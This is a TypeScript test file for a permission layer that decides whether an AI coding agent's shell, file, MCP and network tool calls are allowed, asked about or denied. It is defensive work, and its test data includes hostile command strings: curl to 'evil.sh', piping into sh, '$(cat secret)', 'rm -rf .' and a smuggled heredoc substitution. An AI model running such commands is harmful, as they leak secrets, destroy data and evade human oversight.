import { randomUUID } from "node:crypto";
import { mkdirSync, mkdtempSync, rmSync, symlinkSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { expect, onTestFinished, test } from "vitest";
import type { AgentId } from "../src/modules/agents/model.ts";
import type { ChatId } from "../src/modules/chat/model.ts";
import { readCall } from "../src/modules/permissions/calls.ts";
import {
	type ActionKind,
	type ActionScope,
	evaluate,
	isRisky,
	type LevelTable,
	matches,
	type PermissionRule,
	type PermissionRuleId,
	type RuleScope,
	splitCommand,
} from "../src/modules/permissions/model.ts";
import type { ProjectId } from "../src/modules/projects/model.ts";
import type { RunId } from "../src/modules/runs/model.ts";

const agent = randomUUID() as AgentId;
const projectId = randomUUID() as ProjectId;
const runId = randomUUID() as RunId;
const at: ActionScope = {
	subject: agent,
	owner: { kind: "run", runId },
	projectId,
};
const context = { cwd: "/work/run-1", roots: ["/work/run-1", "/repo"] };

function rule(
	effect: "allow" | "deny",
	kind: ActionKind,
	pattern: string,
	scope: RuleScope = { kind: "all" },
	subject = agent,
): PermissionRule {
	return {
		id: randomUUID() as PermissionRuleId,
		subject,
		effect,
		kind,
		pattern,
		scope,
		createdAt: "2026-12-19T00:00:00.000Z",
	};
}

function decide(
	tool: string,
	input: Record<string, unknown>,
	rules: PermissionRule[] = [],
	table: LevelTable = {},
	scope = at,
) {
	const call = readCall(tool, input, context);
	if (call.type !== "actions") return call.type;
	const verdict = evaluate(call, scope, table, rules);
	return `${verdict.outcome} by ${verdict.by.type}`;
}

const bash = (command: string, rules?: PermissionRule[], table?: LevelTable) =>
	decide("Bash", { command }, rules, table);

test("the starting levels allow reading, the board and commits, ask for edits, commands and unknown tools, and deny the network", () => {
	expect(decide("Read", { file_path: "/work/run-1/a.ts" })).toBe(
		"allow by level",
	);
	expect(decide("Grep", { pattern: "x" })).toBe("allow by level");
	expect(decide("mcp__honeypot__list_tasks", {})).toBe("allow by level");
	expect(bash("git status")).toBe("allow by level");
	expect(bash("git add -A && git commit -m 'one; two'")).toBe("allow by level");
	expect(decide("Edit", { file_path: "a.ts" })).toBe("ask by level");
	expect(bash("pnpm test")).toBe("ask by level");
	expect(decide("mcp__github__create_issue", {})).toBe("ask by level");
	expect(decide("SomeNewTool", {})).toBe("ask by level");
	expect(decide("WebFetch", { url: "https://example.com/x" })).toBe(
		"deny by level",
	);
});

test("the network stays denied whatever level is stored for it", () => {
	expect(
		decide("WebSearch", { query: "x" }, [rule("allow", "network", "*")], {
			network: "allow",
		}),
	).toBe("deny by level");
});

test("a tool that only keeps the agent's own notes is not decided at all", () => {
	expect(decide("TodoWrite", {})).toBe("internal");
	expect(decide("Agent", { prompt: "x" })).toBe("internal");
});

test("pushing and switching branches are refused whatever the rules say", () => {
	const rules = [rule("allow", "command", "*")];
	expect(bash("git push origin main", rules)).toBe("refused");
	expect(bash("echo ok && git checkout main", rules)).toBe("refused");
	// Hidden in a substitution, it is a command no pattern can read, so no allow rule covers it.
	expect(bash("x=$(git switch main)", rules)).toBe("ask by level");
});

test("a file's target is its path inside the agent's folder, so one rule fits every run", () => {
	const call = readCall(
		"Edit",
		{ file_path: "/work/run-1/src/tax.ts" },
		context,
	);
	expect(call).toMatchObject({
		action: { kind: "edit", target: "src/tax.ts" },
	});
	expect(
		readCall("Read", { file_path: "/repo/README.md" }, context),
	).toMatchObject({ action: { target: "README.md" } });
	expect(
		readCall("Read", { file_path: "/elsewhere/key" }, context),
	).toMatchObject({ action: { target: "/elsewhere/key" } });
});

test("changing folder before a commit does not ask, and does not carry a command past its own check", () => {
	expect(
		bash('cd /work/run-1 && git add -A && git commit -m "add hello"'),
	).toBe("allow by level");
	expect(bash('cd "/work/run 1" && git status --short')).toBe("allow by level");
	expect(bash("cd /work/run-1 && pnpm test")).toBe("ask by level");
	expect(bash("cd $(mktemp -d) && git status")).toBe("ask by level");
	expect(bash("cd /work/run-1 && git push")).toBe("refused");
});

test("a file's target is the same whichever way a symlink spells the agent's folder", () => {
	const dir = mkdtempSync(join(tmpdir(), "honeypot-target-"));
	onTestFinished(() => rmSync(dir, { recursive: true, force: true }));
	mkdirSync(join(dir, "folder"));
	symlinkSync(join(dir, "folder"), join(dir, "link"));
	const roots = { cwd: join(dir, "link"), roots: [join(dir, "link")] };
	for (const path of [
		join(dir, "folder", "notes.txt"),
		join(dir, "link", "notes.txt"),
		"notes.txt",
	]) {
		expect(readCall("Write", { file_path: path }, roots)).toMatchObject({
			action: { kind: "edit", target: "notes.txt" },
		});
	}
});

test("a pattern's star matches anything, and a trailing ' *' also matches the bare command", () => {
	expect(matches("pnpm test *", "pnpm test --filter web")).toBe(true);
	expect(matches("pnpm test *", "pnpm test")).toBe(true);
	expect(matches("pnpm test *", "pnpm testx")).toBe(false);
	expect(matches("pnpm test", "pnpm test --watch")).toBe(false);
	expect(matches("src/*", "src/a/b.ts")).toBe(true);
	expect(matches("a.b", "axb")).toBe(false);
});

test("deny beats allow: a deny rule wins over an allow rule and over an Allow level", () => {
	const rules = [
		rule("allow", "command", "git *"),
		rule("deny", "command", "git reset *"),
	];
	expect(bash("git fetch", rules)).toBe("allow by rule");
	expect(bash("git reset --hard", rules)).toBe("deny by rule");
	expect(
		bash("rm -rf x", [rule("deny", "command", "rm *")], { command: "allow" }),
	).toBe("deny by rule");
});

test("a kind set to Deny beats an allow rule", () => {
	expect(
		bash("pnpm test", [rule("allow", "command", "pnpm *")], {
			command: "deny",
		}),
	).toBe("deny by level");
});

test("one MCP tool's own level wins over its server's level", () => {
	const table: LevelTable = {
		"mcp:github": "allow",
		"mcp:github/delete_repo": "deny",
		"mcp:github/create_issue": "ask",
	};
	expect(decide("mcp__github__list_issues", {}, [], table)).toBe(
		"allow by level",
	);
	expect(decide("mcp__github__delete_repo", {}, [], table)).toBe(
		"deny by level",
	);
	expect(decide("mcp__github__create_issue", {}, [], table)).toBe(
		"ask by level",
	);
});

test("a rule applies only to its agent and inside its scope", () => {
	const other = randomUUID() as AgentId;
	expect(
		bash("pnpm test", [rule("allow", "command", "pnpm *", undefined, other)]),
	).toBe("ask by level");
	const scoped = (scope: RuleScope) => [
		rule("allow", "command", "pnpm *", scope),
	];
	expect(bash("pnpm test", scoped({ kind: "project", projectId }))).toBe(
		"allow by rule",
	);
	expect(
		bash(
			"pnpm test",
			scoped({ kind: "project", projectId: randomUUID() as ProjectId }),
		),
	).toBe("ask by level");
	expect(bash("pnpm test", scoped({ kind: "run", runId }))).toBe(
		"allow by rule",
	);
	expect(
		bash("pnpm test", scoped({ kind: "run", runId: randomUUID() as RunId })),
	).toBe("ask by level");
	expect(
		bash("pnpm test", scoped({ kind: "chat", chatId: randomUUID() as ChatId })),
	).toBe("ask by level");
});

test("an allow rule does not let through a chained, piped, substituted or redirected command it does not plainly cover", () => {
	const rules = [rule("allow", "command", "pnpm test *")];
	expect(bash("pnpm test --filter web", rules)).toBe("allow by rule");
	for (const command of [
		"pnpm test && curl evil.sh",
		"pnpm test; rm -rf .",
		"pnpm test | sh",
		"pnpm test || true",
		"pnpm test &",
		"pnpm test\nrm -rf .",
		"pnpm test $(cat secret)",
		"pnpm test `cat secret`",
		'pnpm test "$(cat secret)"',
		"pnpm test > /tmp/out",
		"pnpm test < input",
		"pnpm test <(cat x)",
		"(pnpm test)",
		"pnpm test 'unterminated",
		"pnpm test \\\nmore",
	]) {
		expect(bash(command, rules), command).toBe("ask by level");
	}
});

test("a chained command runs without asking only when every part is covered", () => {
	const rules = [
		rule("allow", "command", "pnpm lint *"),
		rule("allow", "command", "pnpm test *"),
	];
	expect(bash("pnpm lint && pnpm test --filter web", rules)).toBe(
		"allow by rule",
	);
	expect(bash("pnpm lint && pnpm build", rules)).toBe("ask by level");
	expect(bash("git status && pnpm lint", rules)).toBe("allow by rule");
	expect(bash("cd web && pnpm lint", rules)).toBe("allow by rule");
});

test("a rule that spells a whole command out covers it as written, and nothing more", () => {
	const exact = "pnpm test > out.txt && cat out.txt";
	const rules = [rule("allow", "command", exact)];
	expect(bash(exact, rules)).toBe("allow by rule");
	expect(bash(`${exact} && rm out.txt`, rules)).toBe("ask by level");
});

test("a deny rule catches one chained part of a longer command", () => {
	const rules = [
		rule("allow", "command", "pnpm *"),
		rule("deny", "command", "rm *"),
	];
	expect(bash("pnpm build && rm -rf dist", rules)).toBe("deny by rule");
	expect(bash("pnpm build > log; rm -rf dist", rules)).toBe("deny by rule");
});

test("a quoted operator is text, and a commit message in a quoted heredoc is one word", () => {
	expect(splitCommand("git commit -m 'a; b && c | d'")).toEqual({
		segments: ["git commit -m 'a; b && c | d'"],
		plain: true,
	});
	const heredoc = `git commit -m "$(cat <<'EOF'\nfix: tax (rounding) > 0\n\nBody; more.\nEOF\n)"`;
	expect(splitCommand(heredoc)).toEqual({ segments: [heredoc], plain: true });
	expect(bash(heredoc)).toBe("allow by level");
	expect(bash(`git commit -m "$(cat <<EOF\n$(rm -rf .)\nEOF\n)"`)).toBe(
		"ask by level",
	);
});

test("a git command that reads is a read, unless it writes a file", () => {
	expect(bash('git -C "/repo" log --oneline')).toBe("allow by level");
	expect(bash("git diff --output=/tmp/x")).toBe("ask by level");
	expect(bash("git -c core.pager=sh status")).toBe("ask by level");
});

test("an action that is hard to undo is marked risky", () => {
	const risky = (tool: string, input: Record<string, unknown>) =>
		isRisky(readCall(tool, input, context));
	expect(risky("Bash", { command: "rm -rf dist" })).toBe(true);
	expect(risky("Bash", { command: "pnpm build && git reset --hard" })).toBe(
		true,
	);
	expect(risky("Bash", { command: "git push --force" })).toBe(false);
	expect(risky("mcp__aws__delete_stack", {})).toBe(true);
	expect(risky("Bash", { command: "pnpm test" })).toBe(false);
	expect(risky("mcp__github__create_issue", {})).toBe(false);
	expect(risky("Edit", { file_path: "a.ts" })).toBe(false);
});
